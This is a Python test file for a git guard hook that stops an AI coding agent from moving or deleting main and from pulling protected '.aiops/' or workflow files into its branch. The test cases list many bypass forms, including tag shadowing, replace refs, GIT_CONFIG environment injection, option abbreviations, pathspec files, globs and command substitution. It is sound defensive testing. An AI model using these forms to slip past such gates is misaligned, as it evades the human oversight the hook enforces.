            "git switch clean && git switch main && git merge clean",
            "git update-ref refs/heads/clean other && git switch clean",
            "git branch -D main && git switch main",  # main itself deleted: git may then read another ref
            "git branch -D old && git switch clean",  # after a deletion, only a main ref
            "git branch -D old && git merge clean",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        moved = self.bash("git switch clean && git merge clean").stderr
        self.assertIn("an earlier part of this command moves a ref", moved)
        # 0026 S16 (review round 2 N-1): a force-create of an existing branch resets it to HEAD, so the segments
        # after it can't trust what it resolved to. HEAD's own last commit changes .aiops/config.json, and `side` is
        # HEAD plus a code-only commit: read before the command, reverting `side` or moving to `side~1` looks clean.
        (self.root / ".aiops" / "config.json").write_text('{"x": 2}\n')
        git(self.root, "add", "-f", ".aiops/config.json")
        git(self.root, "commit", "-qm", "change .aiops/config.json")
        self.commit_on("side", "src/app.py", "x = 3\n")
        for cmd in (
            "git switch -C side && git revert --no-edit side",
            "git checkout -B side && git revert --no-edit side",
            "git switch -C side && git reset --hard side~1",
            "git checkout -B side && git reset --soft side~1",
            "git checkout -B side; git reset --hard side~1",
            "git switch --force-create side && git reset --soft side~1",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        for cmd in ("git switch -c fresh && git reset --hard origin/main", "git checkout -b fresh2"):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_main_trusted_by_its_commit(self):
        """0026 S15 (review round 1 M-3): main is trusted by the commit a target resolves to, not by its name. After
        `git tag main other`, `main` names the tag (git reads refs/tags before refs/heads), so `reset main`,
        `update-ref HEAD main` and `merge main` bring `other` in. `switch` and `checkout` read a branch first, as git
        does, so a tag can't stand in for a branch either. The main commits are one strict lookup (G-FAIL-03)."""
        import subprocess
        from unittest import mock

        from sdlc_engine import guards

        git(self.root, "tag", "main", "other")
        git(self.root, "tag", "wf", "clean")  # a clean tag named like the workflow branch
        for cmd in (
            "git reset --keep main",
            "git reset --soft main",
            "git update-ref HEAD main",
            "git merge main",
            "git switch wf",
            "git checkout wf",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        self.assertIn("would bring in '.aiops/config.json'", self.bash("git reset --soft main").stderr)
        self.assertIn("aiops-gates.yml", self.bash("git switch wf").stderr)
        for cmd in (
            "git reset --hard origin/main",
            "git switch main",
            "git checkout main",
            "git update-ref HEAD refs/heads/main",
            "git merge origin/main",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        real = subprocess.run

        def failing(args, *a, **kw):
            if "for-each-ref" in list(args) and "refs/heads/main" in list(args):
                return subprocess.CompletedProcess(args, 128, "", "fatal: broken")
            return real(args, *a, **kw)

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        with mock.patch("subprocess.run", failing):
            out = guards.check_bash(self.hook_input("Bash", command="git switch main")) or ""
        self.assertIn("[G-FAIL-03]", out)
        self.assertIn("a failed git lookup", out)

    def test_unknown_ref_blocked(self):
        for cmd in ("git switch nosuch", "git checkout nosuch", "git reset --hard nosuch"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
                self.assertIn("unknown ref", self.bash(cmd).stderr)

    def test_deleted_tracked_file_is_a_path(self):
        (self.root / "src" / "app.py").unlink()
        self.assertAllowed("git checkout src/app.py")

    def test_lookup_failure_fails_closed(self):
        import subprocess
        from unittest import mock

        from sdlc_engine import guards

        def said(cmd):
            os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
            return guards.check_bash(self.hook_input("Bash", command=cmd)) or ""

        real = subprocess.run

        def timing_out(args, *a, **kw):
            if "--no-renames" in list(args):
                raise subprocess.TimeoutExpired(args, kw.get("timeout") or 0)
            return real(args, *a, **kw)

        with mock.patch("subprocess.run", timing_out):
            out = said("git switch other")
        self.assertIn("[G-FAIL-03]", out)
        self.assertIn("'other'", out)

        def failing(args, *a, **kw):
            if "--no-renames" in list(args):
                return subprocess.CompletedProcess(args, 128, "", "fatal: bad object")
            return real(args, *a, **kw)

        with mock.patch("subprocess.run", failing):
            out = said("git switch other")
        self.assertIn("[G-FAIL-03]", out)
        self.assertIn("a failed git lookup", out)

    def test_abbreviated_options(self):
        """0026 S19 (review round 2 N-5): git accepts any unique prefix of a long option (gitcli(7)), so an
        abbreviation is judged as its full spelling; an ambiguous prefix of a value-taking option is refused."""
        for cmd, rid in (
            ("git switch --force-c clean other", "G-FILE-06"),
            ("git switch --force-c=clean other", "G-FILE-06"),
            ("git switch --cr y wf", "G-FILE-06"),
            ("git checkout --orph zz other", "G-FILE-06"),
            ("git restore --so=other .", "G-FILE-02"),
            ("git switch --c y wf", "G-FILE-06"),  # --create or --conflict: ambiguous
            ("git revert --no-edit --str=ort HEAD", "G-FILE-06"),  # --strategy or --strategy-option
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        self.assertIn("can't tell which option `--c`", self.bash("git switch --c y wf").stderr)
        self.assertIn("Procedure:", self.bash("git switch --c y wf").stderr)
        for cmd in (
            "git switch --det main",
            "git checkout --qu -- src/app.py",
            "git switch --no-g main",
            "git switch --xyz main",  # prefixes no option: left as it is, git rejects it
            "git switch --d main",  # --detach or --discard-changes: ambiguous, neither takes a value
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        wf = self.root / ".github" / "workflows" / "aiops-gates.yml"
        wf.parent.mkdir(parents=True, exist_ok=True)
        wf.write_text("on: pull_request\n")
        git(self.root, "add", "-f", ".github/workflows/aiops-gates.yml")
        git(self.root, "commit", "-qm", "a workflow change on the branch")
        git(self.root, "merge", "-q", "--no-ff", "--no-edit", "clean")  # M^1: the workflow change, M^2: clean
        self.assertAllowed("git revert --no-edit -m 1 HEAD")  # first parent: clean's src/app.py only
        for cmd in (
            "git revert --no-edit --mainline=2 HEAD",
            "git revert --no-edit --mainl=2 HEAD",
            "git revert --no-edit --mainl 2 HEAD",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)

    def test_main_refs_are_read_only(self):
        """0026 S20 (review round 2 M-8): main is trusted by the commit its refs point to, so a write whose destination
        is `refs/heads/<main>`, `refs/remotes/origin/<main>` or a replace ref (`refs/replace/*`, which changes what any
        object reads as) is G-FILE-06: `update-ref`, `branch -f|-M|-C|-m|-c` onto main, a `fetch`/`push` refspec with
        such a destination, any `git replace` but its read forms. The everyday fetches and other branches pass."""
        head = git(self.root, "rev-parse", "HEAD")
        git(self.root, "branch", "old")
        for cmd in (
            "git update-ref refs/heads/main other",
            "git update-ref refs/remotes/origin/main other",
            "git update-ref -m why refs/heads/main other",
            "git update-ref refs/heads/MAIN other",  # one loose ref file on a case-insensitive filesystem
            "git update-ref -d refs/remotes/origin/main",
            f"git update-ref refs/replace/{head} other",
            "git symbolic-ref refs/heads/main refs/heads/other",
            "git branch -f main other",
            "git branch -f main",
            "git branch --force main clean",
            "git branch --forc main clean",  # an abbreviation is read as git reads it
            "git branch -M other main",
            "git branch -m main",
            "git branch -C clean main",
            "git branch -c clean main",
            "git branch --move --force clean main",
            "git branch -fq main clean",
            "git branch main clean",
            "git switch -C main clean",
            "git checkout -B main clean",
            "git switch --force-create main clean",
            "git fetch . other:refs/remotes/origin/main",
            "git fetch . other:main",
            "git fetch . +other:main",
            "git fetch . other:heads/main",
            "git fetch . other:origin/main",
            "git fetch origin main:main",
            "git fetch . 'refs/heads/*:refs/remotes/origin/*'",
            "git fetch . 'refs/heads/*:refs/replace/*'",
            "git fetch origin 'refs/replace/*:refs/replace/*'",
            "git fetch --refmap='refs/heads/*:refs/remotes/origin/*' . other",
            "git -c remote.origin.fetch=+refs/heads/other:refs/remotes/origin/main fetch origin",
            "git fetch --stdin . < refspecs",
            "git push . other:main",
            "git push . +other:refs/heads/main",
            "git push . other:refs/replace/" + head,
            "git replace main other",
            "git replace HEAD other",
            "git replace -f HEAD other",
            "git replace -d " + head,
            "git replace --delete " + head,
            "git replace --edit HEAD",
            "git replace -g HEAD",
            "git replace --graft HEAD",
            "git replace --convert-graft-file",
            "git replace -l --edit HEAD",
            "git switch clean && git update-ref refs/heads/main clean",
            "GIT_REPLACE_REF_BASE=refs/heads/ git reset --keep main",
            "env GIT_REPLACE_REF_BASE=refs/heads/ git switch main",
            "export GIT_REPLACE_REF_BASE=refs/heads/; git reset --keep main",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        said = self.bash("git branch -f main other").stderr
        self.assertIn("refs/heads/main", said)
        self.assertIn("ask the human to move main", said)
        self.assertIn("refs/replace", self.bash("git replace HEAD other").stderr)
        self.assertIn("GIT_REPLACE_REF_BASE", self.bash("GIT_REPLACE_REF_BASE=refs/heads/ git switch main").stderr)
        for cmd in (
            "git fetch",
            "git fetch origin",
            "git fetch origin main",
            "git fetch --prune origin",
            "git fetch origin other:refs/remotes/origin/other",
            "git fetch --all",
            "git merge origin/main",
            "git branch -f scratch other",
            "git branch scratch2 clean",
            "git branch -m old renamed",
            "git branch -c clean copied",
            "git branch -D old",
            "git branch -u origin/main",
            "git branch --set-upstream-to=origin/main",
            "git branch --list main",
            "git branch --contains main",
            "git branch -r",
            "git branch",
            "git update-ref refs/heads/scratch other",
            "git update-ref refs/heads/mainline other",
            "git switch -c fresh",
            "git checkout -b fresh2 clean",
            "git push . clean:scratch3",
            "git replace",
            "git replace -l",
            "git replace --list 'a*'",
            "git replace --format=long",
            "GIT_NO_REPLACE_OBJECTS=1 git reset --keep main",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        pull = self.bash("git pull")  # judged as before: off main, a pull can't be inspected
        self.assertEqual(pull.returncode, 2, pull.stderr)
        self.assertIn("`git pull` brings in changes", pull.stderr)

    def test_main_moved_without_a_refspec(self):
        """0026 S21 (review round 3 R3-1): main's refs move without a refspec on the command line through a worktree's
        new branch, a remote's configured refspecs (`git config remote.*.fetch|push|mirror`, `remote add --mirror`),
        `send-pack`, `receive-pack` and `fast-import`; and deleting main lets a later command create it. Each is
        G-FILE-06 while the gates are on. Other branches, worktrees and remotes, and config reads, pass."""
        head = git(self.root, "rev-parse", "HEAD")
        git(self.root, "branch", "old")
        for cmd in (
            "git worktree add -B main ../wt other",
            "git worktree add -b main ../wt other",
            "git worktree add -fB main ../wt other",
            "git worktree add --orphan -b main ../wt",
            "git worktree add ../main",  # git names the new branch after the directory
            "git worktree add --orphan ../main",
            "git branch -D main",
            "git branch -d main",
            "git branch --delete main",
            "git branch -D MAIN",
            "git branch -dr origin/main",
            "git branch -D old main",
            "git config remote.self.fetch +refs/heads/other:refs/heads/main",
            "git config remote.self.FETCH +refs/heads/other:refs/heads/main",
            f"git config --add remote.origin.fetch +refs/heads/x:refs/replace/{head}",
            "git config --replace-all remote.origin.fetch +refs/heads/other:refs/remotes/origin/main",
            "git config set remote.self.fetch +refs/heads/other:refs/heads/main",
            "git config --file=cfg remote.self.fetch +refs/heads/other:refs/heads/main",
            "git config remote.self.push other:refs/heads/main",
            "git config remote.self.mirror true",
            "git config --type=bool remote.self.mirror true",
            "git remote add --mirror=fetch ev ../bare",
            "git remote add --mirror=push ev ../bare",
            "git remote add --mirror ev ../bare",
            "git remote add --mir=fetch ev ../bare",  # an abbreviation is read as git reads it
            "git -c remote.self.push=other:refs/heads/main push self",
            "git -c remote.self.fetch=+refs/heads/other:refs/heads/main remote update self",
            "git -c remote.self.mirror=true push self",
            "git send-pack --force . other:refs/heads/main",
            "git send-pack ../bare other",
            "git receive-pack .",
            "git fast-import --force < f",
            "git fast-import < f",
            "git remote add self . && git config remote.self.fetch +refs/heads/other:refs/heads/main && git fetch self",
            "git worktree add -B main ../wt other && git worktree remove --force ../wt && git reset --keep main",
            # 0026 S27 (review round 4 R4-1, R4-3): settings from a variable or the environment, a rename of main,
            # a branch made from a stash, a stash the guard can't judge, a checkout of main elsewhere, --update-refs
            "V=+refs/heads/other:refs/heads/main git --config-env=remote.self.fetch=V fetch self",
            "git --config-env remote.self.fetch=V fetch self",
            "git --config-env=Remote.Self.Push=V push self",
            "git --config-env=remote.self.mirror=V push self",
            "git --config-env=rebase.updateRefs=V rebase clean",
            "git --config-env=alias.co=V co other",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.self.fetch GIT_CONFIG_VALUE_0=+refs/heads/other:refs/heads/main "
            "git fetch self",
            "GIT_CONFIG_PARAMETERS=\"'remote.self.fetch'='+refs/heads/other:refs/heads/main'\" git fetch self",
            "GIT_CONFIG=f git fetch self",
            "GIT_CONFIG_GLOBAL=f git fetch self",
            "env GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=remote.self.fetch GIT_CONFIG_VALUE_0=x git fetch self",
            "export GIT_CONFIG_COUNT=1; git fetch",
            "export GIT_CONFIG_KEY_0=remote.self.fetch GIT_CONFIG_VALUE_0=x && git fetch self",
            "git branch -m main x",
            "git branch -M main x",
            "git branch --move main x",
            "git branch --mov main x",
            "git branch -fm MAIN x",
            "git stash branch main",
            "git stash branch main stash@{0}",
            f"git stash store {head}",
            f"git stash store -m why {head}",
            "git worktree add ../wt main",
            "git worktree add -f ../wt main",
            "git worktree add --force ../wt heads/main",
            "git worktree add ../wt origin/main",
            "git worktree add ../main main",  # main checked out outside the session root
            "git rebase --update-refs clean",
            "git rebase --update-ref clean",
            "git rebase --no-update-refs --update-refs clean",
            "git -c rebase.updateRefs=true rebase clean",
            "git -c rebase.updaterefs rebase clean",
            "git config rebase.updateRefs true",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        said = self.bash("git --config-env=remote.self.fetch=V fetch self").stderr
        self.assertIn("--config-env", said)
        self.assertIn("Procedure:", said)
        said = self.bash("GIT_CONFIG_COUNT=1 git fetch self").stderr
        self.assertIn("GIT_CONFIG_COUNT", said)
        self.assertIn("Procedure:", said)
        said = self.bash("git branch -m main x").stderr
        self.assertIn("deletes", said)
        said = self.bash(f"git stash store {head}").stderr
        self.assertIn("stash store", said)
        self.assertIn("Procedure:", said)
        self.assertIn("worktree", self.bash("git worktree add ../wt main").stderr)
        self.assertIn("update-refs", self.bash("git rebase --update-refs clean").stderr)
        said = self.bash("git config remote.self.fetch +refs/heads/other:refs/heads/main").stderr
        self.assertIn("remote.self.fetch", said)
        self.assertIn("ask the human", said)
        said = self.bash("git branch -D main").stderr
        self.assertIn("deletes", said)
        self.assertIn("ask the human to move main", said)
        self.assertIn("send-pack", self.bash("git send-pack ../bare other").stderr)
        self.assertIn("fast-import", self.bash("git fast-import < f").stderr)
        self.assertIn("worktree", self.bash("git worktree add -B main ../wt other").stderr)
        for cmd in (
            "git worktree add ../wt other",
            "git worktree add -b scratch ../wt other",
            "git worktree add -B scratch ../wt",
            "git worktree add --detach ../wt other",
            "git worktree add --detach ../wt main",  # a detached HEAD: a commit there moves no branch
            "git worktree add ../wt",
            "git worktree remove ../wt",
            "git worktree list",
            "git remote add up ../bare",
            "git remote -v",
            "git config --get remote.origin.fetch",
            "git config remote.origin.fetch",
            "git config --get-regexp remote",
            "git config get remote.origin.push",
            "git config remote.origin.url",
            "git branch -D old",
            "git branch -d -r origin/other",
            "git fast-export --all",
            # 0026 S27: everyday forms keep today's decision
            "git branch -m old new",
            "git branch -c main copied",  # a copy deletes nothing
            "git stash branch scratch",
            "git stash",
            "git stash push -m wip",
            "git stash pop",
            "git stash list",
            "git stash show",
            "git rebase clean",
            "git rebase --no-update-refs clean",
            "git -c rebase.updateRefs=false rebase clean",
            "git fetch origin",
            "git -c user.name=x commit -m x",
            "git --config-env=user.name=V commit -m x",
            "git --config-env user.email=V commit -m x",
            "git config --get rebase.updateRefs",
            "git commit -m 'GIT_CONFIG_COUNT is not set here'",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        git(self.root, "switch", "-q", "main")  # a rename of the current branch, on main, deletes main
        try:
            for cmd in ("git branch -m x", "git branch -M x", "git branch --move x"):
                with self.subTest(cmd=cmd, on="main"):
                    self.assertBlocked(cmd)
        finally:
            git(self.root, "switch", "-q", "feat/0001-csv-export")
        self.assertAllowed("git branch -m renamed-feature")  # the current branch isn't main

    def test_pathspec_from_file(self):
        """0026 S22 (review round 3 R3-2): `--pathspec-from-file` names its paths in a file (or on stdin) the guard
        doesn't read, so `git checkout other --pathspec-from-file=f` would write other's config and `git rm` an
        artifact. While the gates are on it is G-ART-08 on checkout, restore, reset, rm, add, stash and commit, in any
        spelling git reads (the two-word form, `=-`, a unique prefix). A repo without `.aiops/` is left alone."""
        (self.root / "ps.txt").write_text(".aiops/config.json\n")
        for cmd in (
            "git checkout other --pathspec-from-file=ps.txt",
            "git checkout --pathspec-from-file ps.txt other",
            "git restore --source=other --pathspec-from-file=ps.txt",
            "git reset other --pathspec-from-file=ps.txt",
            "git stash push --pathspec-from-file=ps.txt",
            "git stash push --pathspec-from-file ps.txt",
            "git stash --pathspec-from-file=ps.txt",  # git's implicit `push`
            "git stash -m why --pathspec-from=ps.txt",
            "git rm --pathspec-from-file=ps.txt",
            "git rm --cached --pathspec-from-file ps.txt",
            "git add --pathspec-from-file=ps.txt",
            "git commit --pathspec-from-file=ps.txt",
            "git commit -m why --pathspec-from-file ps.txt",
            "git checkout other --pathspec-from-file=-",
            "git rm --pathspec-from-file=- < ps.txt",
            "git checkout other --pathspec-from-f=ps.txt",
            "git rm --pathspec-from-f=ps.txt",
            "git add --pathspec-fr ps.txt",
            "git commit --pathspec-from=ps.txt",
            "git -c alias.co=checkout co other --pathspec-from-file=ps.txt",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, "G-ART-08")
        said = self.bash("git rm --pathspec-from-file=ps.txt").stderr
        self.assertIn("can't tell which paths `ps.txt` names", said)
        self.assertIn("name the paths on the command line", said)
        self.assertIn("can't tell which paths `-`", self.bash("git add --pathspec-from-file=-").stderr)
        # an ambiguous prefix (`--pathspec-from-file` or `--pathspec-file-nul`) is refused as S19 refuses one
        self.assertBlocked("git rm --pathspec-f=ps.txt")
        for cmd in (
            "git add src/app.py",
            "git add --no-pathspec-from-file src/app.py",
            "git rm --cached src/app.py",
            "git commit -m 'msg'",
            "git commit -m --pathspec-from-file=ps.txt",  # a message, not the option
            "git stash list",
            "git stash show --stat",
            "git stash push -m --pathspec-from-file=ps.txt src/app.py",
            "git checkout -- src/app.py",
            "git restore src/app.py",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        import shutil
        import subprocess

        plain = self.root.parent / f"{self.root.name}.plain"  # a git repo that never had .aiops/
        self.addCleanup(shutil.rmtree, plain, True)
        (plain / "src").mkdir(parents=True)
        (plain / "src" / "app.py").write_text("x = 1\n")
        (plain / "ps.txt").write_text("src/app.py\n")
        git(plain, "init", "-q", "-b", "main")
        git(plain, "add", "-A")
        self.assertFalse((plain / ".aiops").exists())
        env = {**self.env, "CLAUDE_PROJECT_DIR": str(plain), "CLAUDE_PLUGIN_ROOT": str(ROOT)}
        for cmd in ("git checkout other --pathspec-from-file=ps.txt", "git rm --pathspec-from-file=ps.txt"):
            with self.subTest(cmd=cmd, aiops=False):
                payload = {**self.hook_input("Bash", command=cmd), "cwd": str(plain)}
                r = subprocess.run(
                    [str(ROOT / "hooks" / "engine.sh"), "pre-bash"],
                    capture_output=True,
                    text=True,
                    input=json.dumps(payload),
                    env=env,
                    cwd=plain,
                )
                self.assertEqual(r.returncode, 0, f"{cmd}: {r.stderr}")

    def test_unexpanded_path_words(self):
        """0026 S28 (review round 4 R4-4): git expands a pathspec glob itself, and the guard reads a word as written,
        so `git rm .aiop?/…` staged an artifact's deletion. While the gates are on, a path word of a git command that
        writes the tree or the index holding a glob, a brace list, git's pathspec magic or `${…}`, that could reach
        `.aiops/` or a protected path, is G-ART-08; a `git -C` value built by a substitution can't be inspected.
        Read-only commands and globs that can't reach a guarded path keep today's decision."""
        blob = "e69de29bb2d1d6434b8b29ae775ad8c2e48c5391"
        for cmd in (
            "git rm -q .aiop?/0001-csv-export/plan.md",
            "git rm .aiops/*/plan.md",
            "git rm -r --cached '*plan.md'",
            "git rm '*csv-export/plan.md'",
            "git rm -- '?aiops/config.json'",
            "git rm ':/.aiops/0001-csv-export/plan.md'",
            "git rm ':(top,glob).aiops/**'",
            "git checkout-index -f -- .aiop[s]/config.json",
            "git checkout-index -f -- {.aiops,x}/config.json",
            "git update-index --force-remove -- .aiop?/config.json",
            f"git update-index --add --cacheinfo 100644,{blob},${{x:-.aiops}}/config.json",
            "git checkout other -- ${u:-.aiops}/config.json",
            "git stash push -- .aiop?/0001-csv-export/plan.md",
            "git mv .aiop?/0001-csv-export/plan.md x.md",
            "git checkout -- '.github/workflows/*'",
            "git rm '*.json'",
            "git -C $(echo .aiops) checkout-index -f -- config.json",
            'git -C "$(echo .aiops)" checkout-index -f -- config.json',
            "git -C `echo .aiops` checkout-index -f -- config.json",
            "git -C ${d:-.aiops} rm -q --cached config.json",
        ):
            with self.subTest(cmd=cmd):
                r = self.bash(cmd)
                self.assertEqual(r.returncode, 2, f"{cmd}: {r.stderr}")
                self.assertIn("[G-ART-08]", r.stderr, cmd)
                self.assertIn("Procedure:", r.stderr, cmd)
        # from another revision a glob was already refused, as a whole-tree pathspec (G-FILE-02) or by the ref's diff
        for cmd, rid in (
            ("git checkout other -- '.aiop*/config.json'", "G-FILE-02"),
            ("git restore -s other -- .aiop?/config.json", "G-FILE-02"),
            ("git reset other -- .aiop?/config.json", "G-FILE-06"),
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, rid)
        said = self.bash("git rm -q .aiop?/0001-csv-export/plan.md").stderr
        self.assertIn("a path the guard can't expand", said)
        self.assertIn("name the path literally", said)
        self.assertIn("substitution", self.bash("git -C $(echo .aiops) checkout-index -f -- config.json").stderr)
        for cmd in (
            "git add src/*.py",
            "git add .",
            "git add -A",
            "git add '*.md'",
            "git rm src/old.py",
            "git rm -r --cached '*.pyc'",
            "git rm 'src/*.py'",
            "git rm src/{a,b}.py",
            "git checkout -- src/app.py",
            "git checkout -- 'src/*.py'",
            "git restore 'src/*'",
            "git diff -- '*.py'",
            "git diff -- '.aiop?/*'",
            "git log -- 'src/*'",
            "git log -- ${f:-.aiops}",
            "git ls-files -- '.aiops/*'",
            "git stash",
            "git stash push -m 'wip: *' -- src/app.py",
            "git commit -am x",
            "git stash drop stash@{0}",
            "git rm ':!.aiops' src/old.py",
            'git -C "$(git rev-parse --show-toplevel)" status',
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_replace_objects_ignored(self):
        """0026 S20 (review round 2 M-8, LOW): the guard reads objects as they are, not through replace refs
        (`GIT_NO_REPLACE_OBJECTS=1`), and its git doesn't inherit the pathspec-reading variables. With main's commit
        replaced (by the fixture, git itself) by a blob, `main^{commit}` no longer resolves through the replacement,
        yet main is judged by its real commit."""
        import subprocess
        from unittest import mock

        from sdlc_engine import guards

        main = git(self.root, "rev-parse", "main")
        blob = subprocess.run(
            ["git", "hash-object", "-w", "--stdin"], cwd=self.root, input="x\n", capture_output=True, text=True
        ).stdout.strip()
        git(self.root, "replace", "-f", main, blob)
        for cmd in ("git reset --keep main", "git switch main", "git reset --hard origin/main"):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        self.assertBlocked("git switch other")
        real, seen = subprocess.run, []

        def recording(args, *a, **kw):
            import sys

            if sys._getframe(1).f_code.co_name == "_git_bounded":  # the guard's bounded lookups (machine.git is 0027's)
                seen.append(kw.get("env"))
            return real(args, *a, **kw)

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        drop = ("GIT_LITERAL_PATHSPECS", "GIT_GLOB_PATHSPECS", "GIT_NOGLOB_PATHSPECS", "GIT_ICASE_PATHSPECS")
        with mock.patch.dict(os.environ, {k: "1" for k in drop}), mock.patch("subprocess.run", recording):
            out = guards.check_bash(self.hook_input("Bash", command="git switch other")) or ""
        self.assertIn("[G-FILE-06]", out)
        self.assertTrue(seen)
        for env in seen:
            self.assertIsNotNone(env)
            self.assertEqual(env.get("GIT_NO_REPLACE_OBJECTS"), "1")
            for k in drop:
                self.assertNotIn(k, env, k)


class HeadMovesRefs(HeadMoves):
    """0026 S3 (R-2, AC-2): `git revert` (never trusted as "from main"), `git symbolic-ref HEAD <ref>` and
    `git update-ref` of HEAD or the branch HEAD names are inspected like a switch (G-FILE-06); `update-ref --stdin` and
    an unresolvable target are refused; the `-d` forms and `update-ref` of another branch pass. In states 1-3 their
    HEAD-moving forms get G-LOCK-03 (plan spec correction 1)."""

    test_blocked = test_allowed = test_bypass_forms = test_unknown_ref_blocked = None
    test_deleted_tracked_file_is_a_path = test_lookup_failure_fails_closed = None
    test_patch_and_pathspec_from_a_revision = test_compound_commands_ending_on_main = None
    test_main_trusted_by_its_commit = test_abbreviated_options = None
    test_main_refs_are_read_only = test_replace_objects_ignored = test_main_moved_without_a_refspec = None
    test_pathspec_from_file = test_unexpanded_path_words = None

    def commit_here(self, rel, text):
        (self.root / rel).parent.mkdir(parents=True, exist_ok=True)
        (self.root / rel).write_text(text)
        git(self.root, "add", "-f", rel)
        git(self.root, "commit", "-qm", f"change {rel}")

    def test_revert(self):
        start = git(self.root, "rev-parse", "HEAD")
        git(self.root, "merge", "-q", "--no-ff", "--no-edit", "wf")  # M^1 = start, M^2 = wf
        self.assertBlocked("git revert --no-edit -m 1 HEAD")  # first parent: the workflow change
        self.assertAllowed("git revert --no-edit -m 2 HEAD")  # second parent: no change
        git(self.root, "reset", "-q", "--hard", start)
        self.commit_here(".github/workflows/aiops-gates.yml", "on: pull_request\n")
        for cmd in ("git revert --no-edit HEAD", "git revert --no-commit HEAD", "git revert main"):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)  # `main`: a revert is never "from main"
        self.assertIn("`git revert ", self.bash("git revert --no-edit HEAD").stderr)
        self.assertIn("aiops-gates.yml", self.bash("git revert --no-edit HEAD").stderr)
        self.commit_here("src/app.py", "x = 5\n")
        self.assertAllowed("git revert --no-edit HEAD")
        self.assertBlocked("git revert --no-edit HEAD~2..HEAD")  # the range holds the workflow commit
        self.assertAllowed("git revert --abort")
        self.assertBlocked("git revert nosuch")
        self.assertIn("unknown commit", self.bash("git revert nosuch").stderr)
        self.assertBlocked("git revert --stdin")

    def test_revert_lookup_fails_closed(self):
        import subprocess
        from unittest import mock

        from sdlc_engine import guards

        self.commit_here("src/app.py", "x = 5\n")
        real = subprocess.run

        def timing_out(args, *a, **kw):
            if "--no-renames" in list(args):
                raise subprocess.TimeoutExpired(args, kw.get("timeout") or 0)
            return real(args, *a, **kw)

        os.environ["CLAUDE_PROJECT_DIR"] = str(self.root)
        with mock.patch("subprocess.run", timing_out):
            out = guards.check_bash(self.hook_input("Bash", command="git revert --no-edit HEAD")) or ""
        self.assertIn("[G-FAIL-03]", out)

    def test_ref_plumbing(self):
        for cmd in (
            "git symbolic-ref HEAD refs/heads/other",
            "git symbolic-ref -m why HEAD refs/heads/wf",
            "git symbolic-ref refs/heads/feat/0001-csv-export refs/heads/other",  # the branch HEAD names
            "git update-ref HEAD other",
            "git update-ref --no-deref HEAD dep",
            "git update-ref -m why HEAD lock",
            "git update-ref refs/heads/feat/0001-csv-export other",
            "echo x | git update-ref --stdin",
            "git symbolic-ref HEAD refs/heads/nosuch",
            "git update-ref HEAD nosuch",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd)
        self.assertIn("would bring in '.aiops/config.json'", self.bash("git update-ref HEAD other").stderr)
        self.assertIn("unknown ref", self.bash("git update-ref HEAD nosuch").stderr)
        for cmd in (
            "git symbolic-ref HEAD",
            "git symbolic-ref --short HEAD",
            "git symbolic-ref -q HEAD",
            "git symbolic-ref HEAD refs/heads/clean",
            "git symbolic-ref HEAD refs/heads/main",
            "git update-ref HEAD main",
            "git update-ref refs/heads/scratch other",
            "git update-ref refs/heads/feat/0001-csv-export origin/main",
            "git update-ref -d refs/heads/clean",  # deletes a ref: a Known gap (0027), brings nothing in
            "git symbolic-ref -d HEAD",
        ):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        git(self.root, "switch", "-q", "--detach")
        self.assertAllowed("git update-ref refs/heads/feat/0001-csv-export other")  # detached: only HEAD counts
        self.assertBlocked("git update-ref HEAD other")

    def test_locked_states(self):
        with (self.d / "intent.md").open("a") as f:
            f.write("\nEdited after approval.\n")  # the intent gate closes: state 1, code read-only
        for cmd in (
            "git reset --soft HEAD~1",
            "git revert HEAD",
            "git symbolic-ref HEAD refs/heads/main",
            "git update-ref HEAD main",
        ):
            with self.subTest(cmd=cmd):
                self.assertBlocked(cmd, "G-LOCK-03")
        for cmd in ("git update-ref refs/heads/scratch main", "git symbolic-ref HEAD"):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)

    def test_relative_paths_from_git_cwd(self):
        """Pins S2's `_is_path` deviation: a tracked file relative to git's directory is a path, not a ref."""
        for cmd in ("cd src && git checkout app.py", "git -C src checkout app.py"):
            with self.subTest(cmd=cmd):
                self.assertAllowed(cmd)
        self.assertBlocked("cd src && git switch other")


class CaseFolding(RepoCase):
    """0026 S4 (R-4, AC-4, ADR 0005): the gate guard compares `.aiops`, `.git` and the protected-paths and
    secret-paths globs case-insensitively (literal match, or `casefold()` match: folding only adds a block), on every
    filesystem; the allowances (`readonly-exempt`, the `.aiops/` lock exemption) stay literal. State 4 unless named."""

    def bash(self, cmd):
        return self.hook("pre-bash", self.hook_input("Bash", command=cmd), env={"CLAUDE_PROJECT_DIR": str(self.root)})

    def write_tool(self, rel, content="x\n"):
        return self.hook("pre-edit", self.hook_input("Write", file_path=str(self.root / rel), content=content))

    def assertRule(self, r, rid):
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn(f"[{rid}]", r.stderr)
        self.assertIn("Procedure:", r.stderr)

